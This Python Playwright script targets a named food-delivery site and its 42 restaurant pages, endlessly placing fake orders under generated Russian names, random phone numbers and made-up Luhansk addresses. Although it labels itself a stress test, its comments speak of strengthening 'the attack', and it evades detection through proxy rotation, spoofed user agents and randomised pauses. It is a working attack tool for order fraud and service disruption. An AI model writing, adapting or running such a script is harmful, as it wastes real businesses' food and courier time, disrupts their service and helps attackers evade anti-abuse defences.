import asyncio
import random
from faker import Faker
from playwright.async_api import async_playwright

fake = Faker("ru_RU")

# Список заведений
restaurants = [
    "https://gonec-eda.ru/store/blinnaya/",
    "https://gonec-eda.ru/store/lastellata/",
    "https://gonec-eda.ru/store/gus-lg/",
    "https://gonec-eda.ru/store/caramel/",
    "https://gonec-eda.ru/store/shaurmapobratski/",
    "https://gonec-eda.ru/store/papa_grill/",
    "https://gonec-eda.ru/store/street-food/",
    "https://gonec-eda.ru/store/osetinskie_pirohi/",
    "https://gonec-eda.ru/store/garazh/",
    "https://gonec-eda.ru/store/pion/",
    "https://gonec-eda.ru/store/mc-dak/",
    "https://gonec-eda.ru/store/kavkazskiy-dvor/",
    "https://gonec-eda.ru/store/grizly-roll/",
    "https://gonec-eda.ru/store/dzhervezh/",
    "https://gonec-eda.ru/store/lfc/",
    "https://gonec-eda.ru/store/shashlyk_life/",
    "https://gonec-eda.ru/store/premiumshaurma/",
    "https://gonec-eda.ru/store/panorama/",
    "https://gonec-eda.ru/store/macintosh/",
    "https://gonec-eda.ru/store/barbecue_lg/",
    "https://gonec-eda.ru/store/choli/",
    "https://gonec-eda.ru/store/planb/",
    "https://gonec-eda.ru/store/cheburek-mi/",
    "https://gonec-eda.ru/store/u-parovoza/",
    "https://gonec-eda.ru/store/mansion/",
    "https://gonec-eda.ru/store/shaurma_club/",
    "https://gonec-eda.ru/store/buton/",
    "https://gonec-eda.ru/store/dastarkhan/",
    "https://gonec-eda.ru/store/7morey_product/",
    "https://gonec-eda.ru/store/dezhavyu/",
    "https://gonec-eda.ru/store/dom-tsvetov/",
    "https://gonec-eda.ru/store/myata/",
    "https://gonec-eda.ru/store/marrakesh/",
    "https://gonec-eda.ru/store/olivia/",
    "https://gonec-eda.ru/store/fabrikakofe/",
    "https://gonec-eda.ru/store/yen-hookah/",
    "https://gonec-eda.ru/store/zooland/",
    "https://gonec-eda.ru/store/dve_palki/",
    "https://gonec-eda.ru/store/two-lions/",
    "https://gonec-eda.ru/store/chelsea/",
    "https://gonec-eda.ru/store/prosto-tsvety/",
    "https://gonec-eda.ru/store/myasnoy_ceh/",
]

lugansk_streets = [
    "улица Советская",
    "улица Андрея Линёва",
    "проспект Курчатова",
    "улица Будённого",
    "улица Оборонная",
    "улица Героев ВОВ",
]

# Фейковые устройства (чтобы казаться разными людьми)
user_agents = [
    "Mozilla/5.0 (Windows NT 10.0; Win64; x64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/121.0.0.0 Safari/537.36",
    "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Mozilla/5.0 (iPhone; CPU iPhone OS 16_6 like Mac OS X) AppleWebKit/605.1.15 (KHTML, like Gecko) Version/16.6 Mobile/15E148 Safari/604.1",
    "Mozilla/5.0 (Linux; Android 10; K) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/114.0.0.0 Mobile Safari/537.36",
]

# Настройка нагрузки
CONCURRENCY = (
    3  # Количество ОДНОВРЕМЕННЫХ потоков браузера (увеличьте, чтобы усилить атаку)
)
USE_PROXIES = (
    True  # Измените на True и создайте proxies.txt, если хотите полную анонимность
)


def load_proxies():
    try:
        with open("proxies.txt", "r") as f:
            return [line.strip() for line in f if line.strip()]
    except FileNotFoundError:
        return []


proxies_list = load_proxies()


def gen_phone():
    tail = "".join(str(random.randint(0, 9)) for _ in range(7))
    return f"959{tail}"


async def run_single_order(playwright, proxy_pool, order_idx):
    # Выбираем случайный прокси, если они есть
    proxy = {"server": random.choice(proxy_pool)} if proxy_pool else None

    # Рандомизируем User-Agent и размер окна
    user_agent = fake.user_agent()
    viewport = {
        "width": random.randint(1024, 1920),
        "height": random.randint(768, 1080),
    }

    browser = await playwright.chromium.launch(headless=True)
    context = await browser.new_context(
        proxy=proxy, user_agent=user_agent, viewport=viewport
    )
    page = await context.new_page()

    # Генерация данных
    first_name = fake.first_name()
    last_name = ""
    telegram = ""

    # Логика: 1/5 фамилия, 1/5 телеграм, 1/10 вместе
    rand_val = random.randint(1, 10)
    if rand_val == 1:
        last_name = fake.last_name()
    elif rand_val == 2:
        telegram = f"@{fake.user_name()}"
    elif rand_val == 3:
        last_name = fake.last_name()
        telegram = f"@{fake.user_name()}"

    address = f"Луганск, {random.choice(lugansk_streets)}, {random.randint(1, 100)}"
    apt_suffix = ""
    if random.random() > 0.5:
        apt_suffix = f"кв. {random.randint(1, 150)}"

    phone = gen_phone()

    try:
        url = random.choice(restaurants)
        await page.goto(url, wait_until="domcontentloaded", timeout=30000)

        # Скролл вниз для имитации чтения
        await page.evaluate("window.scrollTo(0, document.body.scrollHeight/4)")
        await asyncio.sleep(random.uniform(0.5, 1.5))

        # Кликаем случайную категорию
        categories = page.locator(".category-item")
        count_cat = await categories.count()
        if count_cat > 0:
            cat = categories.nth(random.randint(0, count_cat - 1))
            await cat.scroll_into_view_if_needed()
            await cat.click(timeout=10000)
            await asyncio.sleep(2)

        buttons = page.locator("text=Добавить")
        count = await buttons.count()
        if count == 0:
            print(f"[{order_idx}] Товаров нет в {url}")
            return

        button = buttons.nth(random.randint(0, count - 1))
        await button.evaluate("el => el.click()")
        print(f"[{order_idx}] Товар добавлен в корзину.")

        await asyncio.sleep(2)

        # Переходим напрямую в чекаут
        await page.goto("https://gonec-eda.ru/checkout/", wait_until="domcontentloaded")

        await page.wait_for_selector('input[name="billing_first_name"]', timeout=15000)

        # Заполняем форму
        await page.fill('input[name="billing_first_name"]', first_name)
        await page.fill('input[name="billing_last_name"]', last_name)

        # Ввод адреса с автодополнением
        await page.locator('input[name="billing_address_1"]').press_sequentially(
            address, delay=random.randint(50, 100)
        )
        await asyncio.sleep(1.5)
        try:
            suggestions = page.locator(".pac-item")
            if await suggestions.count() > 0:
                await suggestions.first.click()
                await asyncio.sleep(1)
        except:
            pass

        if apt_suffix:
            current_addr = await page.locator(
                'input[name="billing_address_1"]'
            ).input_value()
            await page.locator('input[name="billing_address_1"]').fill(
                f"{current_addr}, {apt_suffix}"
            )

        await page.fill('input[name="billing_phone"]', phone)

        try:
            await page.fill('input[name="telegram"]', telegram)
        except:
            pass

        # Выбираем "Перевод на карту"
        await page.locator('text="Перевод на карту"').first.evaluate("el => el.click()")
        await asyncio.sleep(1)

        # Подтверждаем заказ
        place_order_btn = page.locator("#place_order")
        if await place_order_btn.count() > 0:
            await place_order_btn.evaluate("el => el.click()")
        else:
            await page.locator('text="Подтвердить заказ"').first.evaluate(
                "el => el.click()"
            )

        print(f"[{order_idx}] Ожидание 15с обработки заказа...")
        await asyncio.sleep(15)

        await page.wait_for_selector('text="Заказ оформлен успешно!"', timeout=60000)

        print(f"✅ [УСПЕХ] Заказ {order_idx} оформлен!")
        print(f" ---> Имя: {first_name} {last_name}")
        print(f" ---> Адрес: {address}")
        print(f" ---> Телефон: {phone}")
        print(f" ---> Telegram: {telegram}")

    except Exception as e:
        safe_url = url.split("/")[-2] if "/" in url else "error"
        print(f"[ОШИБКА {order_idx}] в {safe_url}: {str(e).splitlines()[0]}")
    finally:
        await browser.close()


async def worker(playwright, worker_id):
    """Рабочий процесс, который бесконечно генерирует заказы в своей линии"""
    order_counter = 0
    while True:
        order_counter += 1
        global_order_id = f"w{worker_id}-{order_counter}"
        await run_single_order(
            playwright, proxies_list if USE_PROXIES else [], global_order_id
        )
        # Пауза между заказами одного воркера, чтобы не было слишком подозрительно
        await asyncio.sleep(random.randint(1, 5))


async def main():
    print(f"🚀 Запуск стресс-теста. Потоков: {CONCURRENCY}")
    if USE_PROXIES:
        print(f"🛡️ Прокси включены. Загружено {len(proxies_list)} прокси.")

    async with async_playwright() as p:
        tasks = [worker(p, i) for i in range(CONCURRENCY)]
        await asyncio.gather(*tasks)


if __name__ == "__main__":
    try:
        asyncio.run(main())
    except KeyboardInterrupt:
        print("\nОстановка стресс-теста...")
